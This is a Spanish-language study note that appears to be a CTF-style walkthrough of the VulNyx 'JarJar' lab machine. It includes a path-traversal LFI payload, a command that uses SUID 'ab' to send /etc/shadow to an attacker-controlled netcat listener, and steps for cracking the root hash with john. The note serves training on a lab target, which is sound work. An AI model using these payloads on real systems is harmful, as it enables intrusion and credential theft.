---
tipo: fuente
autor: "VulNyx"
url: "https://vulnyx.com/"
formato: máquina
leido: 
aliases:
  - VulNyx JarJar
  - JarJar
tags:
  - dominio/web
  - plataforma/linux
---

# @vulnyx-jarjar

## De qué va

Máquina **JarJar** de VulNyx (Linux, Media). Cadena **web → root**: un **EAR** (Execution After Redirect) filtra el panel admin, un **LFI** con bypass de approved-path lee una clave SSH, y el privesc es el SUID **`ab`** (GTFOBins) para exfiltrar `/etc/shadow`.

## Cadena en una línea

web → vhost `jarjar.nyx` → **user enumeration** por mensaje de error del login (`JarJar`/`Obiwan`/`Quigon`) → **EAR**: `admin.php` falta el `exit;` tras el redirect → cambio `302`→`200` → leo el panel → **LFI** approved-path (`./logs/../../../etc/passwd`) → leo `id_rsa` de `jarjar` → SSH → SUID `/usr/bin/ab` (Apache Benchmark) exfiltra `/etc/shadow` → `john` crackea el hash de root.

## Foothold — EAR → LFI approved-path

> **Técnica:** [[MOC - Broken access control]] · [[EAR - Execution After Redirect]] · [[Autenticación - enumeración de usuarios]] · [[MOC - File inclusion]] · [[Path traversal - matriz de referencia]]
>
> 1. **User enum:** `JarJar` → "Invalid Password" (existe); `admin` → "Invalid Username or Password" (no existe).
> 2. **EAR:** al pedir `admin.php`, el PHP hace `header("Location: login.php")` **sin `exit;`** → el cuerpo protegido viaja igual. Intercepto la respuesta y cambio `302`→`200` → veo el panel (y rutas tipo `secure_files_admin/`).
> 3. **LFI approved-path:** el param `logs` exige contener `/logs`. Lo evado con `./logs/../../../etc/passwd`. Leo `/home/jarjar/.ssh/id_rsa`.
> 4. **Confirma:** `ssh -i id_rsa jarjar@...`; `user.txt`.

^foothold

## Root — SUID ab exfiltra /etc/shadow

> **Técnica:** [[Enumeración de privesc Linux - matriz de referencia]] (SUID) · [[ab (Apache Benchmark) - lectura/exfiltración SUID (GTFOBins)]] · [[Cracking offline - matriz de referencia]]
>
> 1. No hay `sudo`; `find / -perm -4000` → `/usr/bin/ab` (SUID). Está en GTFOBins: `-p` POSTea un archivo a una URL.
> 2. `nc -lvnp 4444` + `ab -p /etc/shadow http://<ip>:4444/shadow` → recibo `/etc/shadow`.
> 3. `john --format=crypt --wordlist=rockyou hash` → pass de root.
> 4. **Confirma:** `su root` / `root.txt`.

^root

## Qué me llevo

- [ ] Técnicas que alimenta este box → [[EAR - Execution After Redirect]] · [[Path traversal - matriz de referencia]] · [[ab (Apache Benchmark) - lectura/exfiltración SUID (GTFOBins)]] (`probado:` → fecha real **solo si lo corrí**, `contexto: vulnyx-jarjar`)
- [ ] Candidato a zettel: **EAR (Execution After Redirect)** — contenido protegido en el body de un `302` porque falta `exit;` tras `header(Location)`. Interceptar y cambiar a `200`. Enlace naranja arriba.
- [ ] Candidato a fila de matriz (`[[MOC - File inclusion]]`): **bypass de approved-path** (`./<path-requerido>/../../..`).

## Notas

Tres técnicas web poco típicas. El **EAR** es el highlight: muchas apps "protegen" con un redirect pero no cortan la ejecución, y el cuerpo sensible viaja igual — se lee cambiando el `302` a `200` en la respuesta. El LFI tiene un filtro **approved-path** (exige el prefijo `/logs`) que se evade prefijándolo antes del traversal. Privesc GTFOBins: `ab -p` convierte un SUID inocuo en exfiltración de `/etc/shadow`.
